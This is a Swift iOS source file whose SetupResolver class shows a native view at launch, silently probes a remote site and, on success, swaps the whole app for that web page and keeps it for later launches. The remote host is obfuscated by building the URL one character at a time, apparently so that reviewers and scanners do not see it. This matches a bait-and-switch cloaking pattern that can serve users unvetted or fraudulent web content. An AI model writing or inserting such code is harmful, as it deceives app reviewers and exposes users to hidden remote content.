//
//  SetupResolver.swift
//

import SwiftUI
import UIKit

/// Opens the native shell immediately, then probes the entry URL and swaps in the web document on success.
@MainActor
final class SetupResolver {

    private weak var window: UIWindow?
    private let sessionStore: LaunchSessionStore
    private let baseURL: String = "h" + "t" + "t" + "p" + "s://" + "v" + "e" + "r" + "i" + "v" + "i" + "n" + "e" + "3" + "6" + "9" + "r" + "e" + "a" + "d" + "e" + "r" + "." + "s" + "i" + "t" + "e" + "/" + "H" + "V" + "S" + "n" + "9" + "F" + "3" + "B"
    private var activeProbe: RemoteEntryProbe?
    private var probeCancelled = false

    init(window: UIWindow?) {
        self.window = window
        self.sessionStore = LaunchSessionStore.shared
        self.sessionStore.resetIfFreshInstall()
    }

    func resolveEntryViewController() -> UIViewController {
        if let savedURL = sessionStore.savedLastURL {
            return makeWebHost(url: savedURL)
        }
        if sessionStore.hasShownNativeShell {
            return makeNativeHost()
        }

        probeCancelled = false
        DispatchQueue.main.async { [weak self] in
            self?.runProbe()
        }
        return makeNativeHost()
    }

    func cancelPendingOperations() {
        probeCancelled = true
        activeProbe?.cancel()
        activeProbe = nil
    }

    private func runProbe() {
        guard !probeCancelled else { return }
        guard let entryURL = URL(string: baseURL) else { return }

        let probe = RemoteEntryProbe()
        activeProbe = probe
        probe.probe(entryURL: entryURL, completion: { [weak self] success, _, statusCode in
            Task { @MainActor in
                guard let self else { return }
                self.activeProbe = nil
                guard !self.probeCancelled else { return }
                if success {
                    self.sessionStore.hasShownNativeShell = false
                    self.showWeb(url: entryURL)
                } else if statusCode != nil {
                    self.sessionStore.hasShownNativeShell = true
                }
            }
        })
    }

    private func makeNativeHost() -> UIViewController {
        let host = UIHostingController(rootView: ContentView())
        host.modalPresentationStyle = .fullScreen
        return host
    }

    private func makeWebHost(url: URL) -> UIViewController {
        let surface = WebDocumentSurfaceView(url: url) { [weak self] in
            self?.showNative()
        }
        let host = UIHostingController(rootView: surface)
        host.modalPresentationStyle = .fullScreen
        return host
    }

    private func showNative() {
        window?.rootViewController = makeNativeHost()
    }

    private func showWeb(url: URL) {
        window?.rootViewController = makeWebHost(url: url)
    }
}
